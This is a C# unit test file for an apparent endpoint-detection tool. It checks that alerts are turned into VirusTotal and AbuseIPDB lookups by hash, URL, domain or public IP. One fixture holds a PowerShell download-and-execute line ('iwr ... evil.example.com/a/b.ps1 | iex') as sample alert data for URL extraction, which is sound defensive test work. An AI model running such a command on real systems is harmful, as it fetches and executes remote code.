using System.Text.Json.Nodes;
using Xunit;

namespace Edr.Core.Tests;

public class LookupTests
{
    private static Rec Ev(JsonObject o) => new(o);

    private static Row R(string kind, Rec? ev = null, Rec? ban = null, Rec? entry = null) =>
        new() { Kind = kind, Cols = [], Ev = ev, Ban = ban, Entry = entry, Sec = "edr" };

    [Fact]
    public void A_file_alert_is_looked_up_by_its_fingerprint_and_a_known_hash_works_without_the_file()
    {
        var sha = new string('a', 64);
        var e = Ev(new JsonObject { ["blade"] = "realtime", ["process"] = @"C:\Users\x\Downloads\evil.exe", ["sha256"] = sha.ToUpperInvariant() });
        var t = Lookups.VirusTotalTarget(e, _ => true)!;
        Assert.Equal("file", t.Kind);
        Assert.Equal(sha, t.Sha256);
        Assert.Equal($"https://www.virustotal.com/gui/file/{sha}", Lookups.VirusTotalUrl(t));

        var gone = Lookups.VirusTotalTarget(e, _ => false)!;
        Assert.Equal("hash", gone.Kind);
        Assert.Equal(t.Arg.Split('|')[1], Lookups.ParseArg(gone.Arg)!.Sha256);
        Assert.Null(Lookups.VirusTotalTarget(Ev(new JsonObject { ["blade"] = "realtime", ["process"] = @"C:\gone.exe" }), _ => false));
    }

    [Fact]
    public void A_command_line_with_a_public_web_address_is_looked_up_as_that_address_without_secrets()
    {
        var e = Ev(new JsonObject { ["blade"] = "realtime", ["process"] = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                                    ["detail"] = "powershell -c \"iwr https://user:pw@evil.example.com/a/b.ps1?token=[hidden] | iex\"" });
        var t = Lookups.VirusTotalTarget(e, _ => false)!;
        Assert.Equal("url", t.Kind);
        Assert.Equal("https://evil.example.com/a/b.ps1", t.Value);
        Assert.StartsWith("https://www.virustotal.com/gui/search/https%3A%2F%2Fevil.example.com", Lookups.VirusTotalUrl(t));
        Assert.Equal(t, Lookups.ParseArg(t.Arg));

        Assert.Equal("http://cdn.example.org:8080/x.bin?v=2", Lookups.FirstUrl("get http://cdn.example.org:8080/x.bin?v=2)."));
        Assert.Null(Lookups.FirstUrl("http://localhost:5000/x http://192.168.1.10/a http://intranet/x http://nas.contoso.local/y"));
    }

    [Fact]
    public void A_network_alert_with_only_a_host_name_is_looked_up_as_a_web_site()
    {
        var e = Ev(new JsonObject { ["blade"] = "realtime", ["destHost"] = "Bad-Site.example.net.", ["destIp"] = "203.0.113.9" });
        var t = Lookups.VirusTotalTarget(e, _ => false)!;
        Assert.Equal(("domain", "bad-site.example.net"), (t.Kind, t.Value));
        Assert.Null(Lookups.VirusTotalTarget(Ev(new JsonObject { ["blade"] = "realtime", ["destHost"] = "printer.contoso.local" }), _ => false));
        Assert.Null(Lookups.VirusTotalTarget(Ev(new JsonObject { ["blade"] = "system", ["detail"] = "https://github.com/x" }), _ => true));
    }

    [Fact]
    public void Only_public_addresses_get_an_IP_reputation_check()
    {
        Assert.Equal("203.0.113.5", Lookups.ReputationIp(R("fail", Ev(new JsonObject { ["blade"] = "wail2ban", ["ip"] = "203.0.113.5" }))));
        Assert.Equal("198.51.100.7", Lookups.ReputationIp(R("ban", ban: Ev(new JsonObject { ["ip"] = "198.51.100.7" }))));
        Assert.Equal("2001:db8::1", Lookups.ReputationIp(R("event", Ev(new JsonObject { ["blade"] = "realtime", ["destIp"] = "2001:db8::1" }))));
        foreach (var ip in new[] { "192.168.1.5", "10.0.0.1", "127.0.0.1", "::1", "fe80::1", "0.0.0.0", "255.255.255.255", "224.0.0.251", "ff02::1" })
            Assert.Null(Lookups.ReputationIp(R("fail", Ev(new JsonObject { ["blade"] = "wail2ban", ["ip"] = ip }))));
        Assert.Null(Lookups.ReputationIp(R("excl", entry: Ev(new JsonObject { ["ip"] = "203.0.113.5" }))));

        var pages = Lookups.IpReputationPages("203.0.113.5");
        Assert.Equal(["https://www.abuseipdb.com/check/203.0.113.5", "https://www.virustotal.com/gui/ip-address/203.0.113.5"], pages.Select(p => p.Url));
    }

    [Fact]
    public void Single_alerts_get_the_two_lookup_actions_and_bulk_selections_do_not()
    {
        var old = ActionBuilder.FileExists;
        ActionBuilder.FileExists = _ => false;
        try
        {
            var ev = Ev(new JsonObject { ["blade"] = "wail2ban", ["ip"] = "203.0.113.5", ["id"] = "1", ["title"] = "x" });
            var r = R("fail", ev) with { Sec = "wail2ban" };
            var acts = ActionBuilder.For([r], _ => null, _ => null, _ => false, _ => true, _ => false);
            Assert.Contains(acts, a => a.Kind == ActionKind.CheckIpReputation && a.Arg == "203.0.113.5");

            var file = R("event", Ev(new JsonObject { ["blade"] = "ioc", ["sha256"] = new string('b', 64), ["id"] = "2", ["title"] = "y" }));
            Assert.Contains(ActionBuilder.For([file], _ => null, _ => null, _ => false, _ => true, _ => false), a => a.Kind == ActionKind.VirusTotal && a.Label == "Scan with VirusTotal");

            var two = ActionBuilder.For([r, R("fail", ev)], _ => null, _ => null, _ => false, _ => true, _ => false);
            Assert.DoesNotContain(two, a => a.Kind is ActionKind.CheckIpReputation or ActionKind.VirusTotal);
        }
        finally { ActionBuilder.FileExists = old; }
    }
}
